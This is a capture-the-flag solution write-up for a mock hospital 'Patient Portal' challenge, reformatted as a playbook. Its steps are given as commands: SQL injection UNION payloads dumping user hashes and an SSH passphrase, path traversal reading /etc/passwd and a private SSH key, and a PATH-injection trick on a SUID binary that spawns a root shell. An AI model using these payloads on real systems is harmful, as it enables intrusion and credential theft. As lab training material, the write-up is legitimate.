# Patient Portal — Solution

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-4B667DF58A9A4E1A`
> Repository: EspilonOrg/EspilonCTF-2026-Writeups
> Original path: Misc/Patient_Portal/solve/solve.md
> Source: https://github.com/EspilonOrg/EspilonCTF-2026-Writeups/blob/23430d6c1e622139d47cd4e4a7b1ec588f711588/Misc/Patient_Portal/solve/solve.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

Multi-stage challenge: SQLi → Admin Panel → Path Traversal → SSH Access → SUID Privesc → Root Flag: <REDACTED_FLAG>

## Concept

Multi-stage challenge: SQLi → Admin Panel → Path Traversal → SSH Access → SUID Privesc → Root Flag: <REDACTED_FLAG>

## Objective

Reproduce the documented solution for Patient Portal — Solution and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Dump table names
- Dump users table
- Dump system_config table
- Crack the admin password

## Tools

strings, file, hashcat, john

## Phases

### exfiltration: Dump table names

Tables found: patients, users, system_config

```bash
/search?q=' UNION SELECT 1,name,3,4,5,6 FROM sqlite_master WHERE type='table'--
```

### exfiltration: Dump users table

Results: admin : e0b7e413c064de43c6c1ca40a8c175a1 (MD5 of SainteMika2026) nurse01 : (irrelevant hash)

```bash
/search?q=' UNION SELECT 1,username,password_hash,role,5,6 FROM users--
```

### exfiltration: Dump system_config table

Key finding: ssh_passphrase = wired-med-013

```bash
/search?q=' UNION SELECT 1,key,value,3,4,5 FROM system_config--
```

### analysis: Crack the admin password

Or use CrackStation / hashcat / john.

```bash
echo -n "SainteMika2026" | md5sum
# e0b7e413c064de43c6c1ca40a8c175a1
```

### analysis: Read /etc/passwd

Confirms user webadmin exists.

```bash
/admin/reports?file=../../../etc/passwd
```

### exfiltration: Extract SSH private key

Save the key to a file locally.

```bash
/admin/reports?file=../../../home/webadmin/.ssh/id_rsa
```

### privilege_escalation: Find SUID binaries

Found: /opt/navi-monitor/vital-check (SUID root)

```bash
find / -perm -4000 -type f 2>/dev/null
```

### analysis: Analyze the binary

The binary calls system("logger -t vital-check 'check complete'") using a relative path for logger.

```bash
strings /opt/navi-monitor/vital-check
```

### exploitation: PATH injection

This spawns a root shell (bash -p preserves the SUID euid).

```bash
echo '#!/bin/bash' > /tmp/logger
echo '/bin/bash -p' >> /tmp/logger
chmod +x /tmp/logger
export PATH=/tmp:$PATH
/opt/navi-monitor/vital-check
```

## Source

- Repository: `EspilonOrg/EspilonCTF-2026-Writeups`
- Path: `Misc/Patient_Portal/solve/solve.md`
- Commit: `23430d6c1e622139d47cd4e4a7b1ec588f711588`
- URL: https://github.com/EspilonOrg/EspilonCTF-2026-Writeups/blob/23430d6c1e622139d47cd4e4a7b1ec588f711588/Misc/Patient_Portal/solve/solve.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
